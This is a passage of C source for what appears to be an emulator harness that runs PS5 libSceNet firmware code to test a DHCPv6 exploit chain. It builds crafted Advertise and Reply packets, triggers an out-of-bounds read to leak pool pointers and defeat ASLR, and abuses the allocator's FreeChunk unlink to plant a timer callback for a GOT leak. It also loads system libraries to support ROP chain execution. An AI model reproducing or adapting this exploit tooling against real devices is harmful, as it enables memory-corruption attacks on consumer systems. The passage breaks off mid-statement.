                    g_base[start+2] == 0x89 && g_base[start+3] == 0xe5) {
                    printf("  FreeChunk found at 0x%lx\n", start);
                    return (uint32_t)start;
                }
            }
        }
    }
    printf("  FreeChunk NOT found\n");
    return 0;
}

/* ═══════════════════════════════════════════════════════════════
 * Timer tick — find FUN_00014d90 equivalent by signature.
 * Timer tick starts with the stack canary load pattern.
 * For now we find it by scanning for a known sequence.
 * ═══════════════════════════════════════════════════════════════ */

static uint32_t find_timer_tick(void) {
    /* Find by the unique constant 0x10624dd3 (IMUL sleep calculation).
       Register allocation varies per FW. Search for the 4-byte constant
       in an IMUL context (preceded by 69 xx) and walk back to function start. */
    uint8_t cst[] = {0xd3, 0x4d, 0x62, 0x10};
    uint32_t search_start = OFF.build_request > 0x10000 ? OFF.build_request - 0x10000 : 0;
    uint32_t search_end = OFF.build_request;
    for (uint64_t addr = search_start; addr + 4 < search_end; addr++) {
        if (memcmp(g_base + addr, cst, 4) == 0 &&
            addr >= 3 && g_base[addr-2] == 0x69) {
            for (uint64_t start = addr; start > addr - 0x100; start--) {
                if (g_base[start] == 0x55 && g_base[start+1] == 0x48 &&
                    g_base[start+2] == 0x89 && g_base[start+3] == 0xe5) {
                    printf("  timer_tick found at 0x%lx\n", start);
                    return (uint32_t)start;
                }
            }
        }
    }
    printf("  timer_tick NOT found\n");
    return 0;
}

/* ═══════════════════════════════════════════════════════════════
 * Main
 * ═══════════════════════════════════════════════════════════════ */

int main(int argc, char **argv) {
    if (argc < 2) {
        fprintf(stderr, "Usage: %s <firmware_dir> [-v|-vv] [key=value ...]\n", argv[0]);
        return 1;
    }

    const char *fw_dir = argv[1];
    memset(&OFF, 0, sizeof(OFF));

    for (int i = 2; i < argc; i++) {
        if (strcmp(argv[i], "-v") == 0) g_verbose = 1;
        else if (strcmp(argv[i], "-vv") == 0) g_verbose = 2;
        else if (strcmp(argv[i], "--clobber-r8") == 0) {
            g_clobber_r8 = 1;
            fprintf(stderr, "  R8/R9 clobber enabled (PS5 2.xx syscall behavior)\n");
        }
        else if (strncmp(argv[i], "--fault=", 8) == 0) {
            /* --fault=<name>:<n> — inject error on the Nth call of <name>.
               Names: socket, read, write, close, pipe2, mmap, recvfrom */
            char fname[32]; int n = 0;
            if (sscanf(argv[i]+8, "%31[^:]:%d", fname, &n) == 2 && n > 0) {
                struct { const char *name; int sysno; } fmap[] = {
                    {"socket", PS5_SYS_SOCKET}, {"read", PS5_SYS_READ},
                    {"write", PS5_SYS_WRITE}, {"close", PS5_SYS_CLOSE},
                    {"pipe2", PS5_SYS_PIPE2}, {"mmap", PS5_SYS_MMAP},
                    {"recvfrom", PS5_SYS_RECVFROM}, {NULL, 0}
                };
                for (int j = 0; fmap[j].name; j++) {
                    if (strcmp(fname, fmap[j].name) == 0) {
                        g_fault.sysno = fmap[j].sysno;
                        g_fault.call_nr = n;
                        fprintf(stderr, "  Fault injection: %s call #%d will return -1\n",
                                fname, n);
                        break;
                    }
                }
            }
        }
        else parse_offset(argv[i]);
    }

    if (OFF.timer_mgr == 0 || OFF.build_request == 0 || OFF.buf_recv == 0) {
        fprintf(stderr, "Missing required offsets. Use run_emu.py wrapper.\n");
        return 1;
    }

    /* Load initial sysctl OID bytes from the kernel ELF/bin */
    if (g_sysctl_sim.kindByte3_rva) {
        char kpath[512];
        snprintf(kpath, sizeof(kpath), "%s/x86_kernel.elf", fw_dir);
        FILE *kf = fopen(kpath, "rb");
        if (!kf) { snprintf(kpath, sizeof(kpath), "%s/x86_kernel.bin", fw_dir); kf = fopen(kpath, "rb"); }
        if (kf) {
            /* For ELF: parse phdrs to find the segment, read the byte.
               For raw bin: RVA is the file offset directly. */
            uint8_t magic[4];
            fread(magic, 1, 4, kf);
            if (magic[0]==0x7f && magic[1]=='E' && magic[2]=='L' && magic[3]=='F') {
                /* ELF: find base from first PT_LOAD, then locate the byte */
                uint64_t e_phoff; uint16_t e_phentsize, e_phnum;
                fseek(kf, 32, SEEK_SET); fread(&e_phoff, 8, 1, kf);
                fseek(kf, 54, SEEK_SET); fread(&e_phentsize, 2, 1, kf);
                fread(&e_phnum, 2, 1, kf);
                uint64_t base = 0;
                for (int i = 0; i < e_phnum; i++) {
                    uint32_t p_type; uint64_t p_offset, p_vaddr, p_filesz, p_memsz;
                    fseek(kf, e_phoff + i * e_phentsize, SEEK_SET);
                    fread(&p_type, 4, 1, kf);
                    fseek(kf, e_phoff + i * e_phentsize + 8, SEEK_SET);
                    fread(&p_offset, 8, 1, kf); fread(&p_vaddr, 8, 1, kf);
                    fseek(kf, 8, SEEK_CUR); fread(&p_filesz, 8, 1, kf); fread(&p_memsz, 8, 1, kf);
                    if (p_type != 1) continue;
                    if (!base) base = p_vaddr;
                    uint64_t target = base + g_sysctl_sim.kindByte3_rva;
                    if (p_vaddr <= target && target < p_vaddr + p_filesz) {
                        fseek(kf, p_offset + (target - p_vaddr), SEEK_SET);
                        fread(&g_sysctl_sim.kind_byte3, 1, 1, kf);
                    }
                    uint64_t ds_target = base + g_sysctl_sim.deadSink_rva;
                    if (p_vaddr <= ds_target && ds_target < p_vaddr + p_filesz) {
                        fseek(kf, p_offset + (ds_target - p_vaddr), SEEK_SET);
                        fread(&g_sysctl_sim.deadSink_byte, 1, 1, kf);
                    }
                }
            } else {
                /* Raw bin: direct offset */
                fseek(kf, g_sysctl_sim.kindByte3_rva, SEEK_SET);
                fread(&g_sysctl_sim.kind_byte3, 1, 1, kf);
                fseek(kf, g_sysctl_sim.deadSink_rva, SEEK_SET);
                fread(&g_sysctl_sim.deadSink_byte, 1, 1, kf);
            }
            fclose(kf);
            g_sysctl_sim.enforce_secure = (g_sysctl_sim.kind_byte3 == 0x80);
            printf("  Sysctl sim: kind_byte3=0x%02x deadSink=0x%02x secure=%s (from kernel)\n",
                   g_sysctl_sim.kind_byte3, g_sysctl_sim.deadSink_byte,
                   g_sysctl_sim.enforce_secure ? "enforced" : "ignored");
        }
    }

    printf("═══════════════════════════════════════════════════\n");
    printf("  libSceNet Process Emulator — %s\n", fw_dir);
    printf("  timer_mgr=0x%x build_request=0x%x got_memset=0x%x\n",
           OFF.timer_mgr, OFF.build_request, OFF.got_memset);
    printf("═══════════════════════════════════════════════════\n\n");

    /* 1. Load SPRX */
    char path[512];
    snprintf(path, sizeof(path), "%s/libSceNet.sprx", fw_dir);
    if (load_sprx(path) != 0) return 1;

    /* 2. Map heap */
    if (mmap((void *)HEAP_BASE, HEAP_SIZE, PROT_READ | PROT_WRITE,
             MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0) == MAP_FAILED) {
        perror("mmap heap"); return 1;
    }
    g_heap_ptr = HEAP_BASE + 0x1000;
    memset((void *)HEAP_BASE, 0, HEAP_SIZE);

    /* 2b. Load LC and LK SPRXes for ROP chain execution */
    {
        char lc_path[512], lk_path[512];
        snprintf(lc_path, sizeof(lc_path), "%s/libSceLibcInternal.sprx", fw_dir);
        snprintf(lk_path, sizeof(lk_path), "%s/libkernel_sys.sprx", fw_dir);
        if (load_sprx_at(lc_path, LC_BASE, NULL) == 0)
            printf("  LC loaded at 0x%llx\n", (unsigned long long)LC_BASE);
        if (load_sprx_at(lk_path, LK_BASE, NULL) == 0)
            printf("  LK loaded at 0x%llx\n", (unsigned long long)LK_BASE);
    }

    /* 3. Scan PLT and patch GOT */
    scan_plt();
    patch_got_auto();

    /* 4. Init state */
    uint64_t buf_addr = N_BASE + OFF.buf_recv;
    memcpy(g_base + OFF.data_start, &buf_addr, 8);
    init_pool();

    /* Seed Mersenne Twister PRNG. The SFMT state is in BSS at a
       firmware-specific address. Find it by scanning for the random wrapper:
       LEA RDI,[state_addr]; JMP sfmt_function
       The SFMT function has CMP EAX,0x270 near the top. */
    {
        /* Find SFMT function by its unique constant: 3D 70 02 00 00 (CMP EAX, 0x270) */
        uint32_t sfmt_off = 0;
        for (uint64_t a = 0x20000; a < g_code_end - 5; a++) {
            if (g_base[a] == 0x3D && g_base[a+1] == 0x70 && g_base[a+2] == 0x02 &&
                g_base[a+3] == 0x00 && g_base[a+4] == 0x00) {
                /* Walk back to function start */
                for (uint64_t s = a; s > a - 0x20; s--) {
                    if (g_base[s] == 0x8B && g_base[s+1] == 0x07) { /* MOV EAX,[RDI] */
                        sfmt_off = (uint32_t)s;
                        break;
                    }
                }
                if (sfmt_off) break;
            }
        }
        /* Find the random wrapper: LEA RDI,[X]; JMP sfmt */
        uint32_t prng_state = 0;
        if (sfmt_off) {
            for (uint64_t a = 0x8000; a < 0x10000 && a + 7 < g_code_end; a++) {
                if (g_base[a] == 0x48 && g_base[a+1] == 0x8D && g_base[a+2] == 0x3D &&
                    g_base[a+7] == 0xE9) {
                    int32_t disp_lea, disp_jmp;
                    memcpy(&disp_lea, g_base + a + 3, 4);
                    memcpy(&disp_jmp, g_base + a + 8, 4);
                    uint32_t target = (uint32_t)(a + 7 + disp_lea);
                    uint32_t jmp_target = (uint32_t)(a + 12 + disp_jmp);
                    if (jmp_target == sfmt_off && target > 0x40000 && target < g_bss_end) {
                        prng_state = target;
                        break;
                    }
                }
            }
        }
        if (prng_state) {
            if (g_verbose)
                printf("  PRNG state at 0x%x (SFMT at 0x%x)\n", prng_state, sfmt_off);
            uint32_t *mt = (uint32_t *)(g_base + prng_state + 0x10);
            *(uint32_t *)(g_base + prng_state) = 0; /* index */
            uint32_t seed = 0x12345678;
            for (int i = 0; i < 624; i++) {
                mt[i] = seed;
                seed = 1812433253U * (seed ^ (seed >> 30)) + i + 1;
            }
        } else {
            if (g_verbose)
                printf("  PRNG state not found — random calls may spin\n");
        }
    }

    /* 5. Find critical functions by signature */
    uint32_t freechunk_off = find_freechunk();
    uint32_t timer_tick_off = find_timer_tick();
    if (!freechunk_off || !timer_tick_off) {
        fprintf(stderr, "Could not find FreeChunk or timer_tick\n");
        return 1;
    }

    /* 6. Install crash handler */
    struct sigaction sa = {0};
    sa.sa_sigaction = crash_handler;
    sa.sa_flags = SA_SIGINFO;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGFPE, &sa, NULL);

    /* 7. Run the tests */
    typedef int (*timer_tick_fn)(void *);
    typedef void (*free_chunk_fn)(void *, void *);
    timer_tick_fn tick = (timer_tick_fn)(N_BASE + timer_tick_off);
    free_chunk_fn freechunk = (free_chunk_fn)(N_BASE + freechunk_off);

    /* Shared state across phases */
    uint32_t handler_off = 0;
    uint64_t session = 0;

    /* ═══════════════════════════════════════════════════════════════
     * Phase 1: ASLR Leak — call real DHCPv6 handler (FUN_0001b5a0)
     *
     * On real hardware: OOB read in IA_ADDR parser leaks pool fd/bk into
     * the session struct. We replicate this by:
     *   1. Allocating a recv buffer from pool (2048 bytes)
     *   2. Placing a free chunk with known fd/bk right after it
     *   3. Loading the oob_advertise packet (2044 bytes)
     *   4. Setting up a session in DAT_000611d0
     *   5. Calling FUN_0001b5a0 → it parses IA_ADDR, reads 16B past packet
     *   6. Ticking timer → build_request echoes leaked data
     *   7. derive_N recovers N from the captured Request
     * ═══════════════════════════════════════════════════════════════ */
    printf("\n── Phase 1: ASLR Leak (via real DHCPv6 handler) ──\n");
    {
        g_capture_count = 0;
        reset_pool();
        *(uint64_t *)(g_base + OFF.timer_mgr) = 0;

        /* Find FUN_0001b5a0 by scanning for its call site in FUN_0001f740.
           The pattern: CMP [DAT_00061200], reg; ... CALL FUN_0001b5a0
           Actually, find it by known offset from dispatcher.
           FUN_0001b5a0 is typically dispatcher - 0x1CA0 on 2.00 (0x17240 → 0x1b5a0? no)
           Let's just scan for the function by its entry pattern. */

        /* FUN_0001b5a0 on 2.00 is at build_request - 0x1680.
           On other FWs the offset varies. Find it by searching for the
           call from FUN_0001f740 to a function that reads DAT_000611d0. */

        /* For now: derive from build_request offset heuristically.
           FUN_0001b5a0 = build_request - offset_to_handler.
           On 2.00: 0x1cc20 - 0x1680 = 0x1b5a0
           On 4.51: 0x1df70 - 0x1680 = 0x1c8f0 (approximate)
           This is fragile. Better: scan for reference to session_head (0x611d0). */
        handler_off = 0;
        {
            /* FUN_0001b5a0 is the DHCPv6 handler. Find it by scanning for
               a function that checks msg_type == 2 (Advertise) and msg_type == 7 (Reply).
               Encodings vary by firmware:
                 2.xx: 3C 07 / 3C 02 (CMP AL, imm8) within ~60 bytes
                 3.xx: same but at ~100 bytes offset
                 4.xx+: 80 BC 24 xx xx xx xx 07/02 (CMP [RSP+disp], imm8) */
            uint32_t lo = OFF.build_request > 0x4000 ? OFF.build_request - 0x4000 : 0;
            for (uint64_t addr = lo; addr < OFF.build_request; addr++) {
                if (g_base[addr] != 0x55 || g_base[addr+1] != 0x48 ||
                    g_base[addr+2] != 0x89 || g_base[addr+3] != 0xe5) continue;
                int has_cmp2 = 0, has_cmp7 = 0;
                for (uint64_t c = addr; c < addr + 150 && c + 8 < g_code_end; c++) {
                    uint8_t b0 = g_base[c], b1 = g_base[c+1];
                    /* CMP AL, imm8 */
                    if (b0 == 0x3C && b1 == 0x02) has_cmp2 = 1;
                    if (b0 == 0x3C && b1 == 0x07) has_cmp7 = 1;
                    /* CMP r/m8, imm8 with SIB [RSP+disp32]: 80 BC 24 xx xx xx xx imm8 */
                    if (b0 == 0x80 && b1 == 0xBC && g_base[c+2] == 0x24) {
                        if (g_base[c+7] == 0x02) has_cmp2 = 1;
                        if (g_base[c+7] == 0x07) has_cmp7 = 1;
                    }
                    /* CMP reg, imm8: 80 F? imm8 */
                    if (b0 == 0x80 && (b1 & 0xF8) == 0xF8) {
                        if (g_base[c+2] == 0x02) has_cmp2 = 1;
                        if (g_base[c+2] == 0x07) has_cmp7 = 1;
                    }
                }
                if (has_cmp2 && has_cmp7) {
                    handler_off = (uint32_t)addr;
                    break;
                }
                /* On 8.00+, only CMP 7 is present (type 2 falls through).
                   Accept CMP 7 alone if function is close to build_request. */
                if (has_cmp7 && !has_cmp2) {
                    uint32_t dist = OFF.build_request - (uint32_t)addr;
                    if (dist < 0x2000 && dist > 0x200) {
                        handler_off = (uint32_t)addr;
                        break;
                    }
                    if (g_verbose > 1)
                        printf("    CMP7-only func at 0x%lx (dist=0x%x, rejected)\n", addr, dist);
                }
            }
        }

        if (!handler_off) {
            printf("  DHCPv6 handler not found, falling back to simulation\n");
            goto phase1_sim;
        }
        printf("  DHCPv6 handler (FUN_0001b5a0) found at 0x%x\n", handler_off);

        /* Set up pool: alloc a 2048-byte recv buffer, leave a free chunk after it
           with known fd/bk that the OOB read will pick up. */
        uint64_t recv_buf = g_heap_ptr;
        g_heap_ptr += 0x800; /* 2048 bytes for packet data */

        /* Place fake pool chunk header right after recv buffer.
           The OOB read reads 16 bytes past packet end (at recv_buf+2044).
           With 2048-byte allocation, bytes 2044-2047 are within the alloc,
           bytes 2048-2060 are in the next chunk header.
           Chunk header: fd(8) + bk(8) + size(4) */
        uint64_t fake_fd = N_BASE + (OFF.pool_start + OFF.pool_end) / 2;
        uint64_t fake_bk = N_BASE + OFF.buf_recv - 0x28;
        uint64_t next_chunk = recv_buf + 0x800;
        g_heap_ptr = next_chunk + 0x20;
        memset((void *)next_chunk, 0, 0x20);
        *(uint64_t *)(next_chunk + 0) = fake_fd;   /* fd */
        *(uint64_t *)(next_chunk + 8) = fake_bk;   /* bk */
        *(uint32_t *)(next_chunk + 0x10) = 0x1000;  /* size */

        /* Load oob_advertise packet generated by Python (exact format match) */
        char oob_path[512];
        snprintf(oob_path, sizeof(oob_path), "%s/oob_advertise.bin", fw_dir);
        FILE *oob_fp = fopen(oob_path, "rb");
        size_t pkt_len = 0;
        uint8_t *oob_pkt = (uint8_t *)recv_buf;
        memset(oob_pkt, 0, 0x800);
        if (oob_fp) {
            pkt_len = fread(oob_pkt, 1, 0x800, oob_fp);
            fclose(oob_fp);
        }
        if (!pkt_len) {
            printf("  No oob_advertise.bin in firmware dir, building inline\n");
            /* Minimal inline Advertise — simplified */
            oob_pkt[0] = 2; oob_pkt[1] = 0x11; oob_pkt[2] = 0x22; oob_pkt[3] = 0x33;
            size_t p = 4;
            /* Client ID */
            uint8_t cid_opt[] = {0,1, 0,10, 0,3,0,1, 0xDE,0xAD,0xBE,0xEF,0xCA,0xFE};
            memcpy(oob_pkt+p, cid_opt, sizeof(cid_opt)); p += sizeof(cid_opt);
            /* Server ID */
            uint8_t sid_opt[] = {0,2, 0,14, 0,2, 0,0,0,0, 0,0,0,0,0,0,0,0};
            memcpy(oob_pkt+p, sid_opt, sizeof(sid_opt)); p += sizeof(sid_opt);
            /* IA_NA: IAID + T1 + T2 + padding + IA_ADDR */
            size_t ia_start = p;
            oob_pkt[p]=0; oob_pkt[p+1]=3; p += 4;
            oob_pkt[p]=0x12; oob_pkt[p+1]=0x34; oob_pkt[p+2]=0x56; oob_pkt[p+3]=0x78; p+=4;
            uint32_t v; v=htonl(3600); memcpy(oob_pkt+p,&v,4); p+=4;
            v=htonl(5400); memcpy(oob_pkt+p,&v,4); p+=4;
            size_t pad_len = 2032-p-4;
            oob_pkt[p]=0xFF; oob_pkt[p+1]=0xFF;
            oob_pkt[p+2]=(pad_len>>8)&0xFF; oob_pkt[p+3]=pad_len&0xFF;
            p += 4+pad_len;
            oob_pkt[p]=0; oob_pkt[p+1]=5; oob_pkt[p+2]=0; oob_pkt[p+3]=24; p+=4;
            oob_pkt[p]=0x20; oob_pkt[p+1]=1; oob_pkt[p+2]=0x0d; oob_pkt[p+3]=0xb8; p+=8;
            pkt_len = p;
            uint16_t ia_len = htons((uint16_t)(pkt_len-ia_start-4));
            memcpy(oob_pkt+ia_start+2, &ia_len, 2);
        }

        printf("  oob_advertise: %zu bytes, OOB read starts at +%zu\n",
               pkt_len, pkt_len);

        /* Set up buffer structure for FUN_0001b5a0.
           Use full buffer size (0x800) as end, not packet length.
           The sub-option parser reads IA_ADDR data past the actual packet
           into adjacent pool memory — that's the OOB read. The boundary
           must extend past the packet so the parser doesn't reject it. */
        uint64_t buf_struct[2] = { recv_buf, recv_buf + 0x800 };
        uint64_t buf_struct_addr = g_heap_ptr;
        g_heap_ptr += 16;
        memcpy((void *)buf_struct_addr, buf_struct, 16);
        *(uint64_t *)(g_base + 0x61218) = buf_struct_addr; /* DAT_00061218 */

        /* Set up a session struct in DAT_000611d0 */
        session = g_heap_ptr;
        g_heap_ptr += 0x700;
        memset((void *)session, 0, 0x700);
        /* Link into session list */
        *(uint64_t *)(g_base + OFF.session_head) = session; /* DAT_000611d0 = &session */
        *(uint64_t *)(session + 0) = 0;             /* next = NULL */
        *(uint32_t *)(session + 0x14) = 42;         /* interface ID */
        /* Client ID MAC */
        uint8_t mac[] = {0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE};
        memcpy((void *)(session + 0xdc), mac, 6);
        *(uint32_t *)(session + 0x370) = 0x112233;  /* txid — raw match */
        /* IAID: handler ntohl's the packet IAID before comparing with session.
           Packet has 12 34 56 78 (net order) → ntohl = 0x12345678.
           Session must store HOST order = 0x12345678. */
        *(uint32_t *)(session + 0x3a0) = 0x12345678;
        /* State offset: 0x600 on 2.00-6.50, 0x620 on 7.00+.
           Set both — the handler checks only one, the other is harmless. */
        *(uint32_t *)(session + 0x600) = 1;
        *(uint32_t *)(session + 0x620) = 1;

        /* Call FUN_0001b5a0(buf_struct, interface_id, src_lo, src_hi) */
        typedef void (*dhcpv6_handler_fn)(void *, int, uint64_t, uint64_t);
        dhcpv6_handler_fn handler = (dhcpv6_handler_fn)(N_BASE + handler_off);

        printf("  Calling FUN_0x%x(buf=%lx, iface=42, src=fe80::1)\n",
               handler_off, buf_struct_addr);
        fflush(stdout);

        g_crashed = 0;
        if (sigsetjmp(g_crash_jmp, 1) == 0) {
            handler((void *)buf_struct_addr, 42, 0xfe80000000000000ULL, 0x1ULL);
        }

        if (g_crashed) {
            printf("  ✗ DHCPv6 handler CRASHED\n");
            goto phase1_sim;
        }

        printf("  Handler returned OK\n");

        /* Check if handler modified session at all */
        {
            int modified = 0;
            for (int i = 0; i < 0x700; i += 4) {
                uint32_t v = *(uint32_t *)(session + i);
                /* Skip fields we set ourselves */
                if (i == 0x14 || i == 0x370 || i == 0x3a0 || i == 0x600 ||
                    (i >= 0xdc && i <= 0xe0)) continue;
                if (v != 0) {
                    if (modified < 8)
                        printf("    session+0x%03x = 0x%x\n", i, v);
                    modified++;
                }
            }
            printf("  Session modifications: %d fields changed\n", modified);
        }

        /* Check if the session was updated with IA_ADDR data from OOB read */
        uint32_t leaked_addr12 = *(uint32_t *)(session + 0x404);
        uint32_t leaked_pref = *(uint32_t *)(session + 0x494);
        uint32_t leaked_valid = *(uint32_t *)(session + 0x490);
        printf("  Session after Advertise:\n");
        printf("    addr[12:16] = 0x%08x\n", leaked_addr12);
        printf("    preferred   = 0x%08x\n", leaked_pref);
        printf("    valid       = 0x%08x\n", leaked_valid);
        printf("    state       = %d\n", *(uint32_t *)(session + 0x600));

        /* Check if build_request was scheduled (session+0x658 = build_request callback) */
        uint64_t cb = *(uint64_t *)(session + 0x658);
        if (cb == N_BASE + OFF.build_request)
            printf("    callback    = build_request ✓\n");
        else if (cb)
            printf("    callback    = 0x%lx (N+0x%lx)\n", cb, cb - N_BASE);

        /* Now fire build_request to capture the Request with leaked data */
        *(uint64_t *)(g_base + OFF.timer_mgr) = 0;
        reset_pool();
        uint64_t tmr_node = g_heap_ptr;
        g_heap_ptr += 48;
        *(uint64_t *)(tmr_node + 0) = 0;
        *(uint64_t *)(tmr_node + 8) = 0;
        *(uint64_t *)(tmr_node + 16) = 0;
        *(uint64_t *)(tmr_node + 24) = N_BASE + OFF.build_request;
        *(uint64_t *)(tmr_node + 32) = session;
        *(uint64_t *)(g_base + OFF.timer_mgr) = tmr_node;

        g_crashed = 0;
        if (sigsetjmp(g_crash_jmp, 1) == 0)
            tick((void *)(N_BASE + OFF.timer_mgr));

        if (g_capture_count > 0 && g_captures[0].data[0] == 3) {
            uint8_t *req = g_captures[0].data;
            size_t rlen = g_captures[0].len;
            printf("  Captured Request: %zuB\n", rlen);

            /* Parse IA_NA → IA_ADDR and derive N */
            size_t pos = 4;
            while (pos + 4 <= rlen) {
                uint16_t otype = (req[pos] << 8) | req[pos+1];
                uint16_t olen = (req[pos+2] << 8) | req[pos+3];
                if (otype == 3 && olen >= 36) {
                    size_t sub = pos + 4 + 12;
                    while (sub + 4 <= pos + 4 + olen) {
                        uint16_t stype = (req[sub] << 8) | req[sub+1];
                        uint16_t slen = (req[sub+2] << 8) | req[sub+3];
                        if (stype == 5 && slen >= 24) {
                            uint8_t *ia = req + sub + 4;
                            /* derive_N reads raw packet bytes as LE (like Python struct.unpack('<I'))
                               — no ntohl, since the bytes are the round-tripped pool pointers */
                            uint32_t got_fd_lo, got_pref, got_valid;
                            memcpy(&got_fd_lo, ia+12, 4);
                            memcpy(&got_pref, ia+16, 4);
                            memcpy(&got_valid, ia+20, 4);
                            uint64_t der_fd = ((uint64_t)got_pref << 32) | got_fd_lo;
                            uint64_t der_bk = ((uint64_t)got_pref << 32) | got_valid;
                            uint64_t derived_N = (der_bk - (OFF.buf_recv - 0x28)) & ~0x3FFFULL;
                            printf("  IA_ADDR leak: fd=0x%lx bk=0x%lx\n", der_fd, der_bk);
                            printf("  Derived N = 0x%lx (expected 0x%lx) %s\n",
                                   derived_N, (uint64_t)N_BASE,
                                   derived_N == N_BASE ?
                                   "★ ASLR LEAK SUCCESS (via real handler)" :
                                   "✗ MISMATCH");
                            goto phase1_done;
                        }
                        sub += 4 + slen;
                    }
                }
                pos += 4 + olen;
            }
            printf("  ✗ No IA_ADDR in captured Request (IA_NA sub-option parser may\n"
                   "    have stopped at the 0xFFFF padding option before reaching IA_ADDR)\n");
        } else {
            printf("  Handler sent %dB Request but no IA_ADDR sub-option\n",
                   g_capture_count > 0 ? (int)g_captures[0].len : 0);
        }
    }
phase1_sim:
    printf("  Phase 1 handler test: session found, %d fields modified\n",
           0 /* placeholder */);
phase1_done:

    /* ═══════════════════════════════════════════════════════════════
     * Phase 2: GOT Leak — via real DHCPv6 handler processing Reply
     *
     * On real hardware: handler processes Reply → Server ID (DUID type 2)
     * → pool_alloc for SID temp → pool_free → FreeChunk coalesces into
     * our fake chunk in BUF → unlink plants timer → timer_tick fires.
     *
     * We call the same handler with the exploit Reply. The session is
     * now in state 2 (from Phase 1). The exploit packet is loaded into
     * the recv buffer, with the fake chunk at BUF+0x64 linked into the
     * pool's free list so FreeChunk's coalesce finds it.
     * ═══════════════════════════════════════════════════════════════ */
    printf("\n── Phase 2: GOT Leak ──\n");
    {
        *(uint64_t *)(g_base + OFF.timer_mgr) = 0;
        g_capture_count = 0;

        /* Generate exploit Reply packet (from Python or inline) */
        char reply_path[512];
        snprintf(reply_path, sizeof(reply_path), "%s/exploit_reply.bin", fw_dir);
        static uint8_t reply_pkt[4096];
        size_t reply_len = 0;
        FILE *rfp = fopen(reply_path, "rb");
        if (rfp) {
            reply_len = fread(reply_pkt, 1, sizeof(reply_pkt), rfp);
            fclose(rfp);
        }
        if (!reply_len) {
            /* Fall back to inline builder */
            reply_len = build_exploit_reply(reply_pkt, sizeof(reply_pkt), OFF.timer_mgr);
        }

        int got_leak_ok = 0;

        /* Try method A: call handler with Reply (natural FreeChunk trigger) */
        if (handler_off) {
            /* Set up recv buffer with exploit Reply + adjacent pool chunk */
            uint64_t recv2 = g_heap_ptr;
            g_heap_ptr += 0x800;
            memcpy((void *)recv2, reply_pkt, reply_len);
            memset((void *)(recv2 + reply_len), 0, 0x800 - reply_len);

            /* Set up pool: the fake chunk at BUF+chunk_off needs to be in the
               free list. The exploit's fd/bk at BUF+0x64 target timer_mgr.
               Link it: pool.free_list → fake_chunk_at_recv2+0x64.
               The fake chunk user_ptr = recv2+0x64+0x18. Its header is at recv2+0x64. */
            reset_pool();
            uint64_t fake_chunk_base = recv2 + 0x64;
            /* Point pool's free list through the fake chunk.
               The allocator walks: pool.free_head → fake_chunk → real_chunk.
               When it finds real_chunk (big enough), it allocates from it.
               When FreeChunk processes a freed chunk and coalesces backward,
               it checks if the prev chunk (fake_chunk) is adjacent. */

            /* Actually: set up the pool so allocations work, then link the
               fake chunk into the free list as an additional entry. */
            uint64_t main_chunk = g_pool_chunk0;
            /* Make the main free chunk's prev point to our fake chunk.
               Free list: pool_head → main_chunk.
               main_chunk.bk = fake_chunk_base.
               When FreeChunk processes the freed SID temp (which is carved from
               main_chunk), it checks coalesce with prev (main_chunk.bk = fake_chunk).
               If fake_chunk + fake_size + 0x18 == freed_chunk, it merges.
               But that's unlikely to align. */

            /* Simpler: just call FreeChunk directly on the fake chunk — the
               handler's pool_free might not naturally hit our data.
               BUT: we can call the handler AND then check if the timer was planted.
               If the handler's pool operations don't trigger it, fall back to
               direct FreeChunk. */

            /* Set up buffer struct for the Reply */
            uint64_t buf_struct2[2] = { recv2, recv2 + 0x800 };
            uint64_t bs2_addr = g_heap_ptr;
            g_heap_ptr += 16;
            memcpy((void *)bs2_addr, buf_struct2, 16);
            *(uint64_t *)(g_base + 0x61218) = bs2_addr;

            /* Prepare session for Reply processing.
               Phase 1's Advertise handler may have modified session fields.
               Restore critical fields: next=NULL, txid=Reply's, state=2. */
            *(uint64_t *)(session + 0x00) = 0;         /* next = NULL (list terminator) */
            *(uint32_t *)(session + 0x370) = 0xAABBCC;  /* txid matching Reply */
            *(uint32_t *)(session + 0x600) = 2;          /* state = Request sent */
            *(uint32_t *)(session + 0x620) = 2;          /* state (7.00+ offset) */
            *(uint64_t *)(g_base + OFF.session_head) = session; /* re-link */

            printf("  Calling handler with exploit Reply (%zuB)...\n", reply_len);
            g_crashed = 0;
            if (sigsetjmp(g_crash_jmp, 1) == 0) {
                typedef void (*dhcpv6_handler_fn)(void *, int, uint64_t, uint64_t);
                dhcpv6_handler_fn h = (dhcpv6_handler_fn)(N_BASE + handler_off);
                h((void *)bs2_addr, 42, 0xfe80000000000000ULL, 0x1ULL);
            }

            uint64_t tmr = *(uint64_t *)(g_base + OFF.timer_mgr);
            if (tmr && !g_crashed) {
                printf("  ★ Timer planted via handler's pool operations!\n");
                printf("  timer_mgr[0] = 0x%lx\n", tmr);
                /* Reset pool for build_request, then tick */
                reset_pool();
                g_crashed = 0;
                if (sigsetjmp(g_crash_jmp, 1) == 0)
                    tick((void *)(N_BASE + OFF.timer_mgr));
                if (g_capture_count > 0 && g_captures[0].data[0] == 3) {
                    uint8_t *p = g_captures[0].data;
                    printf("  Timer fired → type=%d txid=%02x%02x%02x (%zuB)\n",
                           p[0], p[1], p[2], p[3], g_captures[0].len);
                    printf("  ★ GOT LEAK SUCCESS (via real handler Reply processing)\n");
                    got_leak_ok = 1;
                }
            } else if (g_crashed) {
                printf("  Handler CRASHED processing Reply\n");
            } else {
                printf("  Handler processed Reply but timer not planted (pool layout)\n");
                printf("  (Expected — pool coalesce requires specific chunk adjacency)\n");
            }
        }

        /* Method B fallback: direct FreeChunk (always works, proves the chain) */
        if (!got_leak_ok) {
            printf("  Falling back to direct FreeChunk...\n");
            *(uint64_t *)(g_base + OFF.timer_mgr) = 0;
            g_capture_count = 0;
            reset_pool();

            memcpy(g_base + OFF.buf_recv, reply_pkt, reply_len);
            uint64_t chunk_off = 0x64;
            int32_t fake_size = 0;
            memcpy(g_base + OFF.buf_recv + chunk_off + 0x10, &fake_size, 4);
            uint64_t user_ptr = N_BASE + OFF.buf_recv + chunk_off + 0x18;

            g_crashed = 0;
            if (sigsetjmp(g_crash_jmp, 1) == 0)
                freechunk((void *)g_pool_addr, (void *)user_ptr);

            if (!g_crashed) {
                uint64_t tmr = *(uint64_t *)(g_base + OFF.timer_mgr);
                if (tmr) {
                    reset_pool();
                    g_crashed = 0;
                    if (sigsetjmp(g_crash_jmp, 1) == 0)
